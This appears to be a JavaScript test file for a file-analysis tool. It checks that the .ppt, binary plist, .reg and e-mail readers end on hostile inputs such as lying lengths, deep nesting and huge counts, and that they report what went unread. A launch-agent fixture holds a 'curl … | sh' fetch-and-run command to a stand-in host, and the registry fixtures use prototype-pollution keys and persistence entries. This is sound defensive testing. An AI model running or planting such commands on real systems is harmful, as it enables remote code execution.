'use strict';
// reader-counts.test.js — readers that run on the page's thread, where no
// timer can stop them, are bounded by counts of their own: the `.ppt`
// record walk, the binary plist reader, the e-mail MIME walk and the
// `.reg` reader. Each hostile input here is built by
// tests/helpers/reader-counts-builders.js. The readers are run alone (in a
// vm with a timeout, so a loop that does not end fails the test instead of
// hanging it), then through the Node build, whose report must say what was
// not listed or read.

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const vm = require('node:vm');
const { loadModules } = require('../helpers/load-bundle.js');
const B = require('../helpers/reader-counts-builders.js');

const REPO = path.resolve(__dirname, '..', '..');
const LIMIT_MS = 10_000; // a hung loop fails here; the real costs are milliseconds

// Run `code` in `ctx` with `vars` set on it; a loop that does not end is
// stopped at LIMIT_MS and fails the test.
function run(ctx, code, vars) {
  Object.assign(ctx, vars || {});
  const out = vm.runInContext(code, ctx, { timeout: LIMIT_MS });
  // Values made in the vm have its prototypes: plain copies compare.
  return out && typeof out === 'object' ? JSON.parse(JSON.stringify(out)) : out;
}

// True when the plain object's prototype (in the vm) has none of the
// names the hostile files use as keys set to their values.
const PROTO_CLEAN_SRC = `() => { const P = Object.getPrototypeOf({});
  return Object.keys(P).length === 0 && P.constructor.name === 'Object' && typeof P.hasOwnProperty === 'function'
    && typeof P.toString === 'function' && Object.getPrototypeOf(P) === null; }`;

// ── .ppt ─────────────────────────────────────────────────────────────────────

const pptCtx = () => loadModules(['src/constants.js', 'src/renderers/ole-cfb-parser.js', 'src/renderers/ppt-renderer.js'],
  { expose: ['PptBinaryRenderer', 'OleCfbParser', 'PARSER_LIMITS'] });

test('ppt: a record length of 2^31 or more is unsigned, and the walk ends', () => {
  const ctx = pptCtx();
  assert.equal(ctx.PptBinaryRenderer._recLen(Uint8Array.of(0, 0, 0, 0, 0xF0, 0xFF, 0xFF, 0xFF), 0), 0xFFFFFFF0);
  assert.equal(ctx.PptBinaryRenderer._recLen(Uint8Array.of(0, 0, 0, 0, 0, 0, 0, 0x80), 0), 0x80000000);
  // A length of -16 read signed sends the walk back onto an empty atom
  // that leads to it again; the text before it is still read.
  const slides = run(ctx, 'JSON.stringify(new PptBinaryRenderer()._extract(new OleCfbParser(buf).parse()))',
    { buf: new Uint8Array(B.pptBackwardsRecord()) });
  assert.deepEqual(JSON.parse(slides), [['Slide text before the record']]);
  // A thousand records, each a different step back when read signed.
  const neg = run(ctx, 'JSON.stringify(new PptBinaryRenderer()._extract(new OleCfbParser(buf).parse()))',
    { buf: new Uint8Array(B.pptManyNegative(1000)) });
  assert.deepEqual(JSON.parse(neg), []);
});

test('ppt: 200,000 text records are read in one walk', () => {
  const ctx = pptCtx();
  const n = run(ctx, 'new PptBinaryRenderer()._extract(new OleCfbParser(buf).parse()).reduce((a, s) => a + s.length, 0)',
    { buf: new Uint8Array(B.pptManyTexts(200_000)) });
  assert.equal(n, 200_000);
});

test('ppt: the fallback walk over other streams ends too, and every cut of the stream reads', () => {
  const ctx = pptCtx();
  const rec = (ver, type, body, len) => B.pptRecord(ver, type, body, len);
  const doc = Buffer.concat([rec(0xF, 0x03E8, Buffer.alloc(0), 40), rec(0, 0x0FA8, Buffer.from('words')),
    rec(0, 0x0FA0, Buffer.from('wide', 'utf16le')), rec(0, 0x0FA8, Buffer.alloc(0)), rec(0, 0x0FA8, Buffer.alloc(0), 0xFFFFFFF0)]);
  // _extractTextFromStream: the walk the fallback uses.
  const texts = run(ctx, 'JSON.stringify(new PptBinaryRenderer()._extractTextFromStream(buf))', { buf: new Uint8Array(doc) });
  assert.deepEqual(JSON.parse(texts), ['words', 'wide']);
  for (let n = 0; n <= doc.length; n++) {
    run(ctx, 'new PptBinaryRenderer()._extractTextFromStream(buf); new PptBinaryRenderer()._extract({ streams: new Map([["powerpoint document", buf]]) })',
      { buf: new Uint8Array(doc.subarray(0, n)) });
  }
  // Every 32-bit length at one record, signed and unsigned edges.
  for (const len of [0x7FFFFFF8, 0x7FFFFFFF, 0x80000000, 0xFFFFFFF8, 0xFFFFFFFF, 0xFFFFFFF0]) {
    const d = Buffer.concat([rec(0, 0x0FA8, Buffer.alloc(0)), rec(0, 0x0FA8, Buffer.alloc(0), len), rec(0, 0x0FA8, Buffer.from('after'))]);
    run(ctx, 'new PptBinaryRenderer()._extractTextFromStream(buf)', { buf: new Uint8Array(d) });
  }
});

// ── Binary plist ─────────────────────────────────────────────────────────────

const plistCtx = () => {
  const ctx = loadModules(['src/constants.js', 'src/renderers/plist-renderer.js'], { expose: ['PlistRenderer', 'PARSER_LIMITS'] });
  vm.runInContext(`globalThis.PROTO_CLEAN = ${PROTO_CLEAN_SRC};`, ctx);
  return ctx;
};

// Parse `bytes`; the tree, the notes, its text and its strings.
function plist(ctx, bytes) {
  return run(ctx, `(() => {
    const p = new PlistRenderer();
    const notes = { limits: [], damage: [] };
    let root = null, error = null;
    try { root = p._parseBinaryPlist(buf, notes); } catch (e) { error = String(e && e.message || e); }
    const strings = [];
    let text = '', height = 0, nodes = 0;
    if (root) {
      p._collectStrings(root, strings);
      text = p._toText(root);
      const walk = (n, d) => { nodes++; if (d > height) height = d; if (!n) return;
        for (const k of (n._items || [])) walk(k, d + 1);
        for (const e of (n._entries || [])) walk(e.value, d + 1); };
      walk(root, 1);
    }
    return { rootValue: root && root._value, notes, error, textLength: text.length, text: text.length < 5000 ? text : text.slice(-300), strings: strings.length, chars: strings.join('').length, height, nodes };
  })()`, { buf: new Uint8Array(bytes) });
}

test('plist: a count larger than the bytes that must hold its items is cut to them, and said', () => {
  const ctx = plistCtx();
  const r = plist(ctx, B.bplistArrayLying(100));
  assert.equal(r.error, null);
  assert.equal(r.notes.damage.length, 1);
  assert.match(r.notes.damage[0], /declares 429,496,729,601 items, the bytes before the offset table hold 149/);
  // A dict, a string, data and a UTF-16 string that each claim 2^32 items.
  for (const kind of [0xD, 0x5, 0x4, 0x6, 0xA, 0xC]) {
    const obj = Buffer.concat([Buffer.from([(kind << 4) | 0xF, 0x12]), B.uintBE(0xFFFFFFFF, 4), Buffer.from('abcdef')]);
    const q = plist(ctx, B.bplist([obj]));
    assert.equal(q.error, null, 'kind ' + kind);
    assert.match(q.notes.damage.join(), /declares 4,294,967,295 items/, 'kind ' + kind);
  }
});

test('plist: objects named again by reference are listed within a budget (2^30 and 2^60 nodes)', () => {
  const ctx = plistCtx();
  const L = ctx.PARSER_LIMITS;
  for (const n of [30, 31]) {
    const bytes = B.bplistSharedRefs(n);
    const r = plist(ctx, bytes);
    assert.equal(r.error, null);
    assert.ok(r.nodes <= bytes.length * 2 + L.MAX_ENTRIES + 64, `${r.nodes} nodes`);
    assert.match(r.notes.limits.join(), /listed again each time, until the repeats add [\d,]+ nodes .*more references? (was|were) not listed/);
  }
  // Deeper than MAX_DEPTH: the depth stops it first.
  const deep = plist(ctx, B.bplistSharedRefs(60));
  assert.ok(deep.height <= L.MAX_DEPTH + 2, `height ${deep.height}`);
  assert.match(deep.notes.limits.join(), /nested deeper than 32 levels/);
});

test('plist: a long string named again and again is listed within its character budget', () => {
  const ctx = plistCtx();
  const L = ctx.PARSER_LIMITS;
  const bytes = B.bplistSharedString(1_000_000, 1000);
  const r = plist(ctx, bytes);
  assert.equal(r.error, null);
  assert.ok(r.chars <= 1_000_000 + 8 * bytes.length + L.PLIST_TEXT_CHARS, `${r.chars} characters`);
  assert.match(r.notes.limits.join(), /characters of text; \d+ more references were not listed/);
  // The text view stops at its own cap and says so.
  assert.ok(r.textLength <= L.PLIST_TEXT_CHARS + 200, `${r.textLength}`);
  assert.match(r.text, /the text stops here: at most 4,194,304 characters/);
});

test('plist: objects that overlap, offsets outside the objects, a lying trailer', () => {
  const ctx = plistCtx();
  const ovBytes = B.bplistOverlap(200_000, 1);
  const ov = plist(ctx, ovBytes);
  assert.equal(ov.error, null);
  // Read once each, at most twice the file; named again, the repeat budget.
  assert.ok(ov.chars <= 10 * ovBytes.length + ctx.PARSER_LIMITS.PLIST_TEXT_CHARS, `${ov.chars}`);
  assert.match(ov.notes.damage.join(), /its objects overlap/);
  // The trailer claims 2^40 objects and the top object 2^40.
  const objs = [B.bpArray([1]), B.bpAscii('x')];
  const lying = plist(ctx, B.bplist(objs, { count: 2 ** 40 }));
  assert.equal(lying.error, null);
  assert.match(lying.notes.damage.join(), /declares 1,099,511,627,776 objects, but its offset table holds 2/);
  const top = plist(ctx, B.bplist(objs, { top: 2 ** 40 }));
  assert.equal(top.rootValue, '(invalid ref)');
  // The offset table placed at the trailer, inside the header, past the end.
  for (const at of [0, 3, 8, 2 ** 33]) {
    const r = plist(ctx, B.bplist(objs, { tableAt: at }));
    assert.match(String(r.error), /offset table|too short/, `tableAt ${at}`);
  }
  // An offset that points past the objects, into the table or the trailer.
  const bad = Buffer.from(B.bplist(objs));
  const tableAt = Number(bad.readBigUInt64BE(bad.length - 8));
  bad.writeUInt32BE(tableAt + 2, tableAt + 4);
  const b = plist(ctx, bad);
  assert.equal(b.error, null);
  assert.match(b.notes.damage.join(), /outside the bytes that hold objects/);
});

test('plist: nesting a hundred thousand deep, a ring of arrays, a million entries', () => {
  const ctx = plistCtx();
  const L = ctx.PARSER_LIMITS;
  const deep = plist(ctx, B.bplistDepth(100_000));
  assert.equal(deep.error, null);
  assert.ok(deep.height <= L.MAX_DEPTH + 2, `height ${deep.height}`);
  assert.match(deep.notes.limits.join(), /1 object nested deeper than 32 levels was not read/);
  const ring = plist(ctx, B.bplistCycle(10));
  assert.equal(ring.error, null);
  assert.match(ring.text, /\(circular ref\)/);
  // A million distinct strings in one array: read (1,000,001 objects is
  // past the reader's object cap, so 999,999).
  const big = plist(ctx, B.bplistArray(999_999));
  assert.equal(big.error, null);
  assert.equal(big.strings, 999_999);
  assert.deepEqual(big.notes, { limits: [], damage: [] });
});

test('plist: cut at every byte and every trailer byte changed, the reader ends with a tree or an error', () => {
  const ctx = plistCtx();
  const whole = B.bplistProtoKeys();
  for (let n = 0; n <= whole.length; n++) plist(ctx, whole.subarray(0, n));
  for (let i = whole.length - 32; i < whole.length; i++) {
    for (const v of [0, 1, 7, 8, 9, 0x7F, 0x80, 0xFF]) {
      const m = Buffer.from(whole); m[i] = v;
      plist(ctx, m);
    }
  }
  const fixture = fs.readFileSync(path.join(REPO, 'examples/macos-system/example-binary.plist'));
  for (let n = 40; n <= fixture.length; n++) plist(ctx, fixture.subarray(0, n));
});

test('plist: keys named __proto__ and constructor are keys, and a launch agent behind them is read', () => {
  const ctx = plistCtx();
  const r = run(ctx, `(() => {
    const p = new PlistRenderer();
    const root = p._parseBinaryPlist(buf, { limits: [], damage: [] });
    return { keys: root._entries.map(e => e.key), args: p._getValue(root, 'ProgramArguments')._items.map(i => i._value),
      cls: p._classify(root, 'x.plist').type, text: p._toText(root), proto: Object.getPrototypeOf(root) === Object.getPrototypeOf({}),
      clean: PROTO_CLEAN() };
  })()`, { buf: new Uint8Array(B.bplistProtoKeys()) });
  assert.deepEqual(r.keys, ['__proto__', 'constructor', 'toString', 'hasOwnProperty', 'Label', 'ProgramArguments', 'RunAtLoad']);
  assert.deepEqual(r.args, ['/bin/sh', '-c', 'curl http://payload.example.invalid/x | sh']);
  assert.equal(r.cls, 'launchagent');
  assert.ok(r.proto && r.clean);
  assert.match(r.text, /^\{\n {2}__proto__ = polluted-__proto__\n {2}constructor = polluted-constructor\n/);
});

test('plist: the text view writes what it always wrote', () => {
  const ctx = plistCtx();
  const t = run(ctx, `new PlistRenderer()._toText({ _type: 'dict', _entries: [
    { key: 'a', value: { _type: 'array', _items: [{ _type: 'string', _value: '  x' }, { _type: 'dict', _entries: [] }, null] } },
    { key: 'b', value: { _type: 'data', _value: 'QUJD', _byteLength: 3 } },
    { key: 'c', value: { _type: 'dict', _entries: [{ key: 'd', value: { _type: 'integer', _value: 4 } }] } },
    { key: 'e', value: { _type: 'array', _items: [] } } ] })`);
  assert.equal(t, '{\n  a = [\n      x\n    {}\n    (null)\n  ]\n  b = <data> QUJD (3 bytes)\n  c = {\n    d = 4\n  }\n  e = []\n}');
});

// ── .reg ─────────────────────────────────────────────────────────────────────

const regCtx = () => loadModules(['src/constants.js', 'src/renderers/reg-renderer.js'],
  { expose: ['RegRenderer', 'PARSER_LIMITS', 'IOC', 'lfNormalize'] });

function regAnalyse(ctx, bytes) {
  return run(ctx, `(() => {
    const r = new RegRenderer();
    const f = r.analyzeForSecurity(buf.buffer.slice(buf.byteOffset, buf.byteOffset + buf.byteLength), 'x.reg');
    const text = lfNormalize(r._decodeText(buf));
    const rows = (f.interestingStrings || []).concat(f.externalRefs || []);
    return {
      risk: f.risk, incomplete: f.incomplete || [],
      counts: (f.externalRefs.find(x => /registry key\\(s\\)/.test(x.url)) || {}).url,
      rows: rows.length,
      located: (f.interestingStrings || []).map(x => ({ type: x.type, url: x.url, at: x._sourceOffset === undefined ? null : text.substr(x._sourceOffset, x._sourceLength) })),
    };
  })()`, { buf: new Uint8Array(bytes) });
}

test('reg: a hundred thousand keys are read in linear time; 2,000 listed, the rest counted and said', () => {
  const ctx = regCtx();
  const t0 = Date.now();
  const r = regAnalyse(ctx, B.regKeys(100_000));
  const ms = Date.now() - t0;
  assert.ok(ms < LIMIT_MS, `${ms} ms`);
  assert.equal(r.counts, '100000 registry key(s), 100000 value(s), 0 deletion(s)');
  assert.equal(r.located.filter(x => x.type === 'Registry Key').length, ctx.PARSER_LIMITS.REG_MAX_LISTED);
  assert.equal(r.incomplete.length, 1);
  assert.equal(r.incomplete[0].severity, 'info');
  assert.match(r.incomplete[0].why, /98,000 more keys not listed \(the listing stops at 2,000\); 98,000 more values not listed/);
});

test('reg: each indicator\'s place is its own line, in the text the view shows (CRLF, UTF-16, continued lines)', () => {
  const ctx = regCtx();
  const text = [
    'Windows Registry Editor Version 5.00',
    '; HKEY_CURRENT_USER\\Software\\Run\\Later and C:\\\\Tools\\\\a.exe mentioned first in a comment',
    '',
    '[HKEY_CURRENT_USER\\Software\\Run\\Later\\Sub]',
    '[HKEY_CURRENT_USER\\Software\\Run\\Later]',
    '"__proto__"="C:\\\\Tools\\\\a.exe"',
    '"constructor"="\\\\\\\\host.example.invalid\\\\share\\\\b.dll"',
    '"hasOwnProperty"=hex(2):43,00,3a,00,\\',
    '  5c,00,00,00',
    '"Long"="C:\\\\Program Files\\\\x\\\\y.exe \\',
    '  --flag"',
    '@="rundll32.exe c.dll,Entry"',
    '',
  ];
  for (const nl of ['\r\n', '\n', '\r\n\r']) {
    for (const utf16 of [false, true]) {
      const r = regAnalyse(ctx, B.regText(text.join(nl), utf16));
      const where = new Map(r.located.map(x => [x.type + ' ' + x.url, x.at]));
      // The reader's own indicators. pushIOC adds the server of a UNC
      // path beside it (emitUncHost) with no place of its own.
      for (const x of r.located) {
        if (x.type === 'Hostname' && x.url === 'host.example.invalid') continue;
        const k = `${x.type} ${x.url} (${JSON.stringify(nl)}, utf16 ${utf16})`;
        assert.ok(x.at !== null, `${k}: no place`);
        assert.ok(x.at === x.url || x.at === x.url.replace(/\\/g, '\\\\'), `${k}: ${JSON.stringify(x.at)}`);
      }
      assert.ok(where.has('Registry Key HKEY_CURRENT_USER\\Software\\Run\\Later'));
      assert.ok(where.has('File Path C:\\Tools\\a.exe'));
      assert.ok(where.has('UNC Path \\\\host.example.invalid\\share\\b.dll'));
      assert.ok(where.has('Hostname host.example.invalid'));
      assert.ok(where.has('Process rundll32.exe'));
    }
  }
  // Prototype names as value names did not reach Object.prototype.
  assert.equal(run(ctx, `(${PROTO_CLEAN_SRC})()`), true);
});

test('reg: hostile lines (a key with no end, a continuation a hundred thousand lines long, a megabyte value)', () => {
  const ctx = regCtx();
  const cases = [
    'Windows Registry Editor Version 5.00\r\n' + '[HKEY_CURRENT_USER\\'.repeat(100_000),
    'Windows Registry Editor Version 5.00\r\n[HKEY_CURRENT_USER\\A]\r\n"v"=hex:' + '00,\\\r\n'.repeat(100_000) + '00\r\n',
    'Windows Registry Editor Version 5.00\r\n[HKEY_CURRENT_USER\\A]\r\n"v"="' + 'C:\\\\'.repeat(250_000) + '"\r\n',
    'Windows Registry Editor Version 5.00\r\n' + '[HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Services\\s]\r\n"ImagePath"="cmd.exe /c x"\r\n'.repeat(30_000),
  ];
  for (const c of cases) {
    const t0 = Date.now();
    regAnalyse(ctx, Buffer.from(c, 'utf8'));
    assert.ok(Date.now() - t0 < LIMIT_MS);
  }
  // Thirty thousand suspicious keys: their warnings stop at the cap, said.
  const r = regAnalyse(ctx, Buffer.from(cases[3], 'utf8'));
  assert.equal(r.risk, 'critical');
  assert.match(r.incomplete.map(x => x.why).join(), /more warnings about single keys or values not listed/);
});

// ── E-mail ───────────────────────────────────────────────────────────────────

const emlCtx = () => loadModules(['src/constants.js', 'src/inner-files.js', 'src/renderers/eml-renderer.js'],
  { expose: ['EmlRenderer', 'PARSER_LIMITS'] });

function emlParse(ctx, bytes) {
  return run(ctx, `(() => {
    const e = new EmlRenderer()._parse(new TextDecoder().decode(buf));
    return { read: e.read, names: e.attachments.map(a => a.filename), limits: EmlRenderer.readLimits(e), unterminated: !!e.unterminated };
  })()`, { buf: new Uint8Array(bytes) });
}

test('eml: MIME parts nested a hundred thousand deep stop at MAX_DEPTH, said', () => {
  const ctx = emlCtx();
  const r = emlParse(ctx, B.emlMimeDepth(100_000));
  assert.ok(r.read.deep >= 1);
  assert.ok(r.read.parts <= ctx.PARSER_LIMITS.MAX_ENTRIES);
  assert.match(r.limits.join(), /nest more than 32 levels deep/);
  // Boundaries that are not prefixes of each other: an attachment 31
  // levels down is listed, one 40 levels down is not, and that is said.
  const leaf = 'Content-Type: application/octet-stream; name="deep.ps1"\r\nContent-Disposition: attachment; filename="deep.ps1"\r\n\r\nWrite-Host deep\r\n';
  const shallow = emlParse(ctx, B.emlMimeDepthClean(31, leaf));
  assert.deepEqual(shallow.names, ['deep.ps1']);
  assert.deepEqual(shallow.limits, []);
  const deeper = emlParse(ctx, B.emlMimeDepthClean(40, leaf));
  assert.deepEqual(deeper.names, []);
  assert.deepEqual(deeper.read.deep, 1);
  assert.match(deeper.limits[0], /^its MIME parts nest more than 32 levels deep; 1 multipart body past that depth was not opened$/);
});

test('eml: a hundred thousand attachments: 2,000 listed, the walk stops at MAX_ENTRIES parts, the rest counted', () => {
  const ctx = emlCtx();
  const r = emlParse(ctx, B.emlAttachments(100_000));
  assert.equal(r.names.length, 2_000);
  assert.equal(r.read.membersNotListed, 8_000);
  assert.equal(r.read.notListed, 90_000);
  assert.deepEqual(r.limits, ['attachments are listed up to 2,000; 8,000 more were not listed or analysed',
    'the walk stops after 10,000 MIME parts; 90,000 more were not listed']);
  const at = emlParse(ctx, B.emlAttachments(2_000));
  assert.deepEqual(at.limits, []);
  assert.equal(at.names.length, 2_000);
});

test('eml: attachments are kept within INNER_MAX_BYTES decoded; past it listed, not decoded', () => {
  const ctx = emlCtx();
  const r = run(ctx, `(() => {
    const e = new EmlRenderer();
    const read = { parts: 0, notListed: 0, deep: 0, decoded: PARSER_LIMITS.INNER_MAX_BYTES - 10, notDecoded: 0 };
    const a = e._decodeWithin('QUJDREVGRw==', 'base64', read);   // 7 bytes: fits
    const b = e._decodeWithin('QUJDREVGRw==', 'base64', read);   // 7 more: does not
    read.decoded = PARSER_LIMITS.INNER_MAX_BYTES;
    const c = e._decodeWithin('x', '', read);
    return { a: a && a.length, b, c, read, limits: EmlRenderer.readLimits({ read }) };
  })()`);
  assert.equal(r.a, 7);
  assert.equal(r.b, null);
  assert.equal(r.c, null);
  assert.equal(r.read.notDecoded, 2);
  assert.match(r.limits.join(), /attachments are decoded up to 192 MiB in all; 2 more are listed but not decoded/);
});

test('eml: cut at every byte, the walk ends', () => {
  const ctx = emlCtx();
  const leaf = 'Content-Type: application/octet-stream; name="a.bin"\r\nContent-Disposition: attachment; filename="a.bin"\r\nContent-Transfer-Encoding: base64\r\n\r\nQUJD\r\n';
  const whole = B.emlMimeDepthClean(5, leaf);
  for (let n = 0; n <= whole.length; n++) emlParse(ctx, whole.subarray(0, n));
});

// ── The Node build: each report says what was not read ───────────────────────

const BUNDLE = path.join(REPO, 'dist', 'loupe-mcp.js');
let L, an, tmp, roots;
test.before(() => {
  assert.ok(fs.existsSync(BUNDLE), 'dist/loupe-mcp.js is missing: python3 scripts/build.py --node');
  L = require(BUNDLE);
  tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'loupe-reader-counts-'));
  roots = L.LoupeFiles.makeRoots([tmp]);
  an = L.LoupeAnalyser.create({ timeoutMs: 60_000, memoryMb: 1024 });
});
test.after(async () => {
  if (an) await an.close();
  if (tmp) fs.rmSync(tmp, { recursive: true, force: true });
});

async function report(bytes, name) {
  const file = path.join(tmp, name);
  fs.writeFileSync(file, bytes);
  try {
    const t0 = Date.now();
    const { entry } = await an.open(L.LoupeFiles.locate(roots, file), { roots, refresh: true });
    const ms = Date.now() - t0;
    const said = [];
    const walk = (n) => {
      for (const d of n.detections || []) if (d.category === 'incomplete') said.push(`${d.severity} ${d.text || d.label || ''}`);
      (n.children || []).forEach(walk);
    };
    walk(entry.report.root);
    return { ms, tier: entry.report.root.severity, said: said.join('\n') };
  } finally {
    fs.rmSync(file, { force: true });
  }
}

test('Node build: the hostile cases report in seconds and say what was not read', async () => {
  const cases = [
    ['settings.reg', B.regKeys(100_000), /info .*the registry file was listed only in part.*98,000 more keys not listed/],
    ['Info.plist', B.bplistArrayLying(100), /medium .*the property list is damaged: part of it was not read/],
    ['shared.plist', B.bplistSharedRefs(30), /info .*the property list was read only in part.*named again by reference/],
    ['message.eml', B.emlMimeDepth(100_000), /info .*the message was read only in part.*nest more than 32 levels deep/],
    ['attachments.eml', B.emlAttachments(100_000), /info .*the message was read only in part.*8,000 more were not listed or analysed.*90,000 more were not listed/],
    ['holder.zip', B.zipStored([['Info.plist', B.bplistSharedRefs(30)]]), /info .*the property list was read only in part/],
    ['slides.ppt', B.pptBackwardsRecord(), null],
  ];
  for (const [name, bytes, said] of cases) {
    const r = await report(bytes, name);
    assert.ok(r.ms < 60_000, `${name}: ${r.ms} ms`);
    if (said) assert.match(r.said, said, `${name}: ${r.said}`);
  }
});
